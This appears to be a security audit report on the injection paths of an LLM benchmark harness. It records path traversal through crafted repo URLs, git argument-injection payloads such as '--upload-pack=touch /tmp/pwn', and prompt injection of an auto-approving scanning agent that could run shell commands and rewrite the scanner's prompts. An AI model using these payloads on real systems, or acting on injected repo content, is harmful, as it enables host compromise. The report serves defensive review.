# SG-4 INJ Trace Results

**Class group**: INJ (SQL, command, path traversal, SSRF/URL injection, XSS, open redirect, XXE, LDAP, API query lang, code eval/SSTI, file upload)
**Partition**: SG-4 (harness)
**Entry points**: `batch-run` (`batch/run.py:135`), `benchmark-run` (`benchmark/run.py:348`), `analyze-misses` (`benchmark/analyze_misses.py:355`). All PRODUCTION (no env gate).

---

## Input Dispositions

### #30 — CLI args, `batch/run.py:135` (repo list, output dir, concurrency)

**DESIGN-INTENT** (#30). Operator-controlled CLI flags (`--re-clone`, `--resume`, `--max-workers` int, `--readonly`, `--upload-dir`). Trust = local. The operator invoking the harness already has full local shell access; the tool writing to `--upload-dir` / spawning workers per the operator's explicit flags is the application's designed purpose. `--max-workers` is `type=int` (type-constrained). `--upload-dir` reaches `collect_results` → `os.makedirs`/`shutil.copytree` (`batch/utils.py:47,73`) but that is the operator choosing the destination directory — removing the flag would remove an intentional feature. No INJ sink is reached with attacker-controlled data.

---

### #31 — CLI args, `benchmark/run.py:348` (targets, config)

**DESIGN-INTENT** (#31). Operator-controlled CLI flags (`--scan-only`, `--judge-only`, `--tally-only`, `--force-rescan`, `--force-rejudge`, `--repos` substring filter, `--findings` ID filter, `--max-workers` int, `--skip-stable`). Trust = local. `--repos`/`--findings` are pure string-substring/ID filters used only for in-memory filtering (`run.py:383,391`); they never reach a command, SQL, path-construction, or URL sink. `--max-workers` is `type=int`. No INJ-class sink reached.

---

### #32 — CLI args, `benchmark/analyze_misses.py:355` (paths)

**DESIGN-INTENT** (#32). Operator-controlled CLI flags (`--finding` ID filter, `--state-file` path, `--verbose` bool). Trust = local. `--state-file` reaches `open(args.state_file)` + `json.load` (`analyze_misses.py:369-370`) — the operator choosing which JSON state file to read is the designed function; the operator already has filesystem access. `--finding` is a string equality filter (`analyze_misses.py:376`). No INJ-class sink reached with attacker-controlled data.

---

### #33 — repo list file, `batch/REPO_LIST.txt` (repo URLs, config trust)

**CANDIDATE** (#33, `clone.py:130,132,136`, CWE-22 Path Traversal / CWE-905)
**CANDIDATE** (#33, `scan.py:206`, CWE-94/CWE-77 Code/Command Injection via prompt-injected agent — RCE on harness host)

#### [VULN-SG4-01] Repo-URL-derived clone target dir enables path traversal (rmtree/makedirs/git clone to arbitrary path)
- **Input**: #33 — repo URLs from `batch/REPO_LIST.txt` (config trust; threat model: anyone who can influence the repo list / repo content is an attacker)
- **Class**: CWE-22 (Path Traversal) / CWE-905
- **Severity**: High
- **Location**: `harness/local_harness/clone.py:130,132,136` (sink); origin `batch/run.py:53-55`
- **Gate 0 (intended behavior?)**: NOT intended. The tool intends to clone into `BATCH_CLONE_BASE_DIR/<repo_name>`. Deriving `<repo_name>` from an unvalidated URL segment and using it to build a filesystem path (then `rmtree`/`makedirs`/`git clone <target>`) is not a designed feature — a repo URL whose last segment is `..` causes the clone target to escape the base dir.
- **Gate 1 (reachable?)**: `shallow_clone` called from `batch/run.py:55` (`cmd_scan`), production entry point `batch-run`. PASS.
- **Gate 2a (attacker-controlled?)**: `parse_repo_list` (`batch/utils.py:16-30`) reads raw lines from `REPO_LIST.txt`, stripping only `#` comments and whitespace — no URL validation. `repo_name_from_url` (`batch/run.py:27-32`) returns `url.rstrip("/").split("/")[-1]` with no path-segment sanitization. Per threat model, the repo list is attacker-influenced in an unattended batch run. Attacker-controlled.
- **Gate 2b (sanitization?)**: No sanitization between URL and path construction. `os.path.join(BATCH_CLONE_BASE_DIR, name)` does NOT neutralize `..`. A URL like `https://evil.com/x/..` yields `name = ".."` → `target_dir = BATCH_CLONE_BASE_DIR/..` (parent of base). `shallow_clone` then `shutil.rmtree(target_dir)` (`clone.py:130`, on `--re-clone`), `os.makedirs(os.path.dirname(target_dir))` (`clone.py:132`), and `git clone <url> <target_dir>` (`clone.py:136`). No scheme allowlist either — `file://`/`ssh://`/local paths accepted by `git clone`.
- **Gate 3 (new capability?)**: Attacker who can only influence the repo list gains arbitrary directory deletion (`rmtree` of parent paths) and arbitrary path write (`git clone` into traversed target). They could not do this without the vulnerability. NEW capability.
- **Entry Point**: `batch-run scan` → `cmd_scan` → `parse_repo_list` → `shallow_clone`
- **Data Flow**: `REPO_LIST.txt` line → `parse_repo_list` (`batch/utils.py:29`) → `urls` → `repo_name_from_url(url)` (`batch/run.py:27`) `name = url.rstrip("/").split("/")[-1]` → `target_dir = os.path.join(BATCH_CLONE_BASE_DIR, name)` (`batch/run.py:54`) → `shallow_clone(url, target_dir)` (`batch/run.py:55`) → `shutil.rmtree(target_dir)` (`clone.py:130`), `os.makedirs(os.path.dirname(target_dir))` (`clone.py:132`), `subprocess.run(["git","clone","--depth","1",url,target_dir])` (`clone.py:136`).
- **Root Cause**: `repo_name_from_url` uses the raw last URL path segment as a directory name with no sanitization of `..` / path separators, and `os.path.join` does not contain it; no URL scheme allowlist.
- **Exploitability**: High if the harness runs unattended over a supplied/external repo list (the documented batch-run model). A single crafted line `https://evil.com/..` (or `https://evil.com/../..`) makes `name = ".."`, and `--re-clone` triggers `shutil.rmtree` of the base dir's parent.

#### [VULN-SG4-02] scan agent launched with Bash/Write/Edit + acceptEdits over attacker-controlled repo content → RCE via prompt injection
- **Input**: #33 (repo URL → clone dir → scan target); the scanned repo content is attacker-controlled per threat model. (Also reached via #35 benchmark path.)
- **Class**: CWE-94 (Code Injection) / CWE-77 (Command Injection) — prompt injection of an auto-accept agent
- **Severity**: High+ (remote code execution on the host running the harness)
- **Location**: `harness/local_harness/scan.py:206-224` (sink); also `harness/local_harness/benchmark/analyze_misses.py:278` (same class, restricted Bash subset but still `acceptEdits`)
- **Gate 0 (intended behavior?)**: The tool intends to scan repos with an LLM agent that has tool access. BUT `--permission-mode acceptEdits` auto-accepts ALL tool uses (no human review) while the agent reads attacker-controlled repo content and holds `Read Write Edit Bash Agent`. Auto-accepting tool execution over untrusted content is NOT the designed security posture — it is a validation gap (a security check — human review — being conditionally skipped). Gate 0 does NOT eliminate.
- **Gate 1 (reachable?)**: `scan_folder` (`scan.py:177`) called from `scan_targets` (`scan.py:320`: `executor.submit(scan_folder_with_retry, ...)`) called from `batch/run.py:96` (`cmd_scan`, `batch-run`) and `benchmark/run.py:197` (`phase_scan`, `benchmark-run`). Both production. PASS.
- **Gate 2a (attacker-controlled?)**: The cloned repo content is attacker-controlled (threat model: "the scanned repo's content is attacker-controlled"). The agent runs with `cwd=folder_path` and `--add-dir folder_path` so it reads attacker-authored files. The prompt (`scan.py:192`) is a fixed string; the attacker vector is the repo file content the agent reads, not the Popen argv. Attacker-controlled. PASS.
- **Gate 2b (sanitization?)**: No sanitization between attacker repo content and the LLM context. `--add-dir` confines Read/Edit file access to `folder_path`, its parent, SKILLS_DIR, PHASES_DIR — but `Bash` is NOT confined to `--add-dir` (arbitrary shell commands), and `acceptEdits` auto-accepts. Notably `--add-dir PHASES_DIR` and `--add-dir SKILLS_DIR` let a prompt-injected agent `Write`/`Edit` the scanner's OWN prompt files (persistent backdoor in the scanner). No effective defense. FAIL.
- **Gate 3 (new capability?)**: Attacker who only supplies a repo to be scanned gains arbitrary command execution (`Bash`), arbitrary file write (`Write`/`Edit` with auto-accept), and persistent compromise of the scanner's prompts (via `--add-dir PHASES_DIR/SKILLS_DIR`) on the harness host. They could not execute commands on the host without this vulnerability. NEW capability. PASS.
- **Entry Point**: `batch-run scan` / `benchmark-run` → clone → `scan_folder`
- **Data Flow**: repo URL (#33 `REPO_LIST.txt` → `parse_repo_list` → `shallow_clone` → `target_dir`) → `folders` → `targets[i]["clone_dir"]` (`batch/run.py:91`) → `scan_targets` → `scan_folder_with_retry` → `scan_folder(folder_path)` (`scan.py:177`) → `subprocess.Popen(["claude","-p",prompt,"--allowedTools","Read","Write","Edit","Bash","Agent","--permission-mode","acceptEdits","--add-dir",folder_path,"--add-dir",os.path.dirname(folder_path),"--add-dir",SKILLS_DIR,"--add-dir",PHASES_DIR], cwd=folder_path)` (`scan.py:206-224`). Agent reads attacker repo content (cwd) → prompt injection → auto-accepted Bash/Write → RCE.
- **Root Cause**: The harness grants the scanning agent `Bash`+`Write`+`Edit`+`acceptEdits` (auto-accept) while its working directory and `--add-dir` include attacker-controlled repo content, and additionally exposes the scanner's own prompt directories (`PHASES_DIR`, `SKILLS_DIR`) as writable.
- **Exploitability**: High. A malicious repo plants prompt-injection content in any scanned file; the agent reads it, and with `acceptEdits` every `Bash`/`Write`/`Edit` tool call auto-executes. No operator interaction required.

---

### #34 — second-order: agent stdout JSON, `scan.py:128,154,247`

**NO-MATCH** (#34). `json.loads(line)` at `scan.py:128,154,247` parses the agent SDK event stream into `event`. The parsed dict fields are used ONLY for: control-flow checks (`event.get("type") == "result"`, `event.get("api_error_status") == 429` at `:128-130`), and numeric aggregation (`event.get("modelUsage")`, `event.get("total_cost_usd")`, token sums at `:154-169`), and an event counter (`event_count += 1` at `:251`). No event field reaches a SQL, command, file-path-construction, URL, HTML, redirect, XML, LDAP, or eval sink. The values are either compared for equality, summed, or counted. No INJ-class sink is reached.

---

### #35 — second-order: scan-result JSON, `benchmark/run.py:59,101`; `analyze_misses.py:450`; `finding_history.py:19`

**CANDIDATE** (#35, `clone.py:75,104`, CWE-88 Argument Injection — no hex-SHA validation)
**CANDIDATE** (#35, `scan.py:206`, same RCE as VULN-SG4-02 via benchmark clone path)

#### [VULN-SG4-03] Unvalidated commit_hash from benchmark JSON into git fetch/checkout (argument injection)
- **Input**: #35 — benchmark JSON `source_code` field parsed into `commit_hash` (`benchmark/run.py:59` `json.load`); second-order trust per inventory.
- **Class**: CWE-88 (Argument Injection / Separator in Parameter) — contrast `vulnhunter-agent/agent/clone.py:205` which validates `_COMMIT_SHA_RE = ^[0-9a-f]{7,40}$`
- **Severity**: High
- **Location**: `harness/local_harness/clone.py:75` (`git fetch --depth=1 origin <commit_hash>`) and `clone.py:104` (`git checkout <commit_hash>`)
- **Gate 0 (intended behavior?)**: NOT intended. The harness means to fetch a specific commit SHA. Passing an unvalidated string as a git ref argument allows git flag injection (`--upload-pack=...`, `--exec=...`). The agent component explicitly guards this (CQ-1/CWE-88 at `agent/clone.py:202-208`); the harness clone omits that guard — a regression, not a feature.
- **Gate 1 (reachable?)**: `clone_at_commit` called from `benchmark/run.py:124` (`phase_clone`), production entry `benchmark-run`. PASS.
- **Gate 2a (attacker-controlled?)**: `load_all_benchmarks` (`run.py:49-66`) reads `*.json` from `BENCHMARK_DIR` (ground truth); `parse_source_url` (`clone.py:10-20`) splits `source_code` on `/` and returns `parts[-1]` as `commit_hash` with NO validation. The inventory marks #35 as second-order attacker-controlled. If the benchmark dataset is supplied/modified by an external party (unattended benchmark run, per threat model), `commit_hash` is attacker-controlled. (Nuance: if ground-truth JSON is treated as static harness data, Gate 2a would fail; per partition framing and inventory trust label, treated as attacker-controlled.)
- **Gate 2b (sanitization?)**: `clone_at_commit` (`clone.py:41-117`) passes `commit_hash` directly into `["git","fetch","--depth=1","origin",commit_hash]` (`:75`) and `["git","checkout",commit_hash]` (`:104`) — argv list (no shell), but git interprets a value starting with `-` as an option (argument injection). NO hex-SHA regex applied. The companion agent code at `agent/clone.py:205` explicitly validates `_COMMIT_SHA_RE.match(commit)` for this exact sink — confirming the guard exists and was omitted here. No effective sanitization. FAIL.
- **Gate 3 (new capability?)**: Argument injection into `git fetch`/`git checkout` can trigger `--upload-pack=<cmd>` (git executes the supplied program) → arbitrary command execution as the harness user; or fetch from an attacker-controlled remote. The attacker (benchmark-data supplier) gains code execution on the benchmark host they could not otherwise obtain. NEW capability. PASS.
- **Entry Point**: `benchmark-run` → `load_all_benchmarks` → `deduplicate_targets` → `phase_clone` → `clone_at_commit`
- **Data Flow**: `BENCHMARK_DIR/*.json` → `json.load` (`run.py:59`) → `finding["source_code"]` → `parse_source_url` (`run.py:61`, `clone.py:10-20`) `commit_hash = parts[-1]` → `deduplicate_targets` (`run.py:77`) → `target["commit_hash"]` → `phase_clone` → `clone_at_commit(repo_url, commit_hash, target_dir)` (`run.py:124-126`) → `subprocess.run(["git","fetch","--depth=1","origin",commit_hash])` (`clone.py:75`) and `subprocess.run(["git","checkout",commit_hash])` (`clone.py:104`). No `_COMMIT_SHA_RE` applied.
- **Root Cause**: `clone_at_commit` accepts `commit_hash` from URL parsing without the hex-SHA regex that the agent component (`agent/clone.py:205`) enforces for the identical git fetch/checkout sinks.
- **Exploitability**: Requires influence over benchmark ground-truth JSON (e.g., a supplied dataset). A `source_code` URL ending in `--upload-pack=sh%20-i` (or `-c`/`--exec`) yields `commit_hash` starting with `-`, parsed by git as an option. Concrete: `https://x/x/tree/--upload-pack=touch%20/tmp/pwn` → `git fetch --depth=1 origin --upload-pack=touch /tmp/pwn` → file creation on host.

#### [VULN-SG4-04] (shared with #33/#35) benchmark path reaches the same scan-agent RCE sink
- The benchmark clone dir (`os.path.join(CLONE_BASE_DIR, key)`, `run.py:84`) flows to `scan_targets` → `scan_folder` → the `scan.py:206` Popen with the same `Bash`+`Write`+`Edit`+`acceptEdits`+`--add-dir PHASES_DIR/SKILLS_DIR` exposure as VULN-SG4-02. Same finding, different feed path (#35 benchmark JSON → clone → scan). Not a separate fix from VULN-SG4-02.

---

### #36 — second-order: LLM judge JSON, `benchmark/judge.py:142`

**NO-MATCH** (#36). `json.loads(text)` at `judge.py:142` parses the LLM judge response into `judgments`. The parsed fields (`finding_id`, `detected` bool, `confidence`, `reasoning`, `matched_finding_id`) are used ONLY for: storage into `state["judgments"]` (`benchmark/run.py:289-299`), aggregation in `generate_tally` (`tally.py:36-58`), and writing to a local Markdown report (`tally.py:177-185`: `f"**Reasoning**: {f['reasoning']}"`). The Markdown report is a local `.md` file, not an HTML/web context — no XSS sink. No judgment field reaches a SQL, command, file-path-construction, URL, redirect, XML, LDAP, or eval sink. The `reasoning`/`suggested_change` strings written to `.md` files (also `analyze_misses.py:336-345`) are report text, not executable/interpretable input to any INJ sink. No INJ-class sink reached.

---

## CROSS-CLASS Findings

- **CROSS-CLASS (#33, `scan.py:213-214`, suspected class: NAV)** — `--add-dir folder_path` and `--add-dir os.path.dirname(folder_path)` expose the clone base dir and parent to the scanning agent. If the clone dir name or content is used for downstream access-control or routing decisions, this is a NAV (authorization/IDOR) surface. (Primary classification here is INJ via prompt injection; flagging the access-scope exposure for the NAV agent.)
- No body/ID inputs in this partition trigger the NAV CWE-915/CWE-639 mandatory gates (no request bodies or resource IDs — this is a local CLI harness).

---

## Absent-Input / Conditional Validation Bypass Analysis

All app-layer auth fields for SG-4 are `NONE` (local CLI harness; no credential checks on the operator). There are no security-critical code blocks gated by an input whose absence would fail open — the harness unconditionally trusts the operator and the supplied repo list / benchmark data. The `acceptEdits` auto-accept at `scan.py:206`/`analyze_misses.py:278` is unconditional (not gated by any input), so it is a standing exposure rather than a CVB. No Conditional Validation Bypass findings.

---

## Completeness Check

| # | Disposition |
|---|---|
| 30 | DESIGN-INTENT (operator CLI) |
| 31 | DESIGN-INTENT (operator CLI) |
| 32 | DESIGN-INTENT (operator CLI) |
| 33 | CANDIDATE — VULN-SG4-01 (path traversal, clone.py:130/132/136) + VULN-SG4-02 (RCE, scan.py:206) |
| 34 | NO-MATCH (JSON fields → control flow / stats only) |
| 35 | CANDIDATE — VULN-SG4-03 (CWE-88, clone.py:75/104) + VULN-SG4-04 (RCE, scan.py:206, shared with #33) |
| 36 | NO-MATCH (LLM judge JSON → state / markdown report only) |

All 7 inputs resolved. Every row has a disposition.
